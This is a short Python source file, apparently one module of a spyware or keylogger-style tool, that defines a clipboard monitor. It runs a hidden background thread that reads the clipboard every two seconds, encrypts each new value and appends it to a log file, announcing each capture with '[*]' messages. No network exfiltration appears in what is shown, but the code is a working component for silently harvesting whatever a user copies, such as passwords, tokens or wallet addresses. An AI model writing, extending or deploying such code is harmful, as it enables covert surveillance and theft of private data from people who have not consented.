import pyperclip
import time
import threading
from src.crypto import Crypto

class ClipboardMonitor:
    def __init__(self, log_file="clipboard_logs.txt"):
        self.log_file = log_file
        self.crypto = Crypto()
        self.last_clip = ""
        self.is_running = False

    def monitor(self):
        while self.is_running:
            try:
                current_clip = pyperclip.paste()
                if current_clip and current_clip != self.last_clip:
                    self.last_clip = current_clip
                    encrypted = self.crypto.encrypt(f"CLIPBOARD: {current_clip}")
                    with open(self.log_file, "a") as f:
                        f.write(encrypted + "\n")
                    print(f"[*] Clipboard captured: {current_clip[:30]}...")
            except:
                pass
            time.sleep(2)  # Check every 2 seconds

    def start(self):
        self.is_running = True
        thread = threading.Thread(target=self.monitor, daemon=True)
        thread.start()
        print("[*] Clipboard monitor started.")

    def stop(self):
        self.is_running = False
        print("[*] Clipboard monitor stopped.")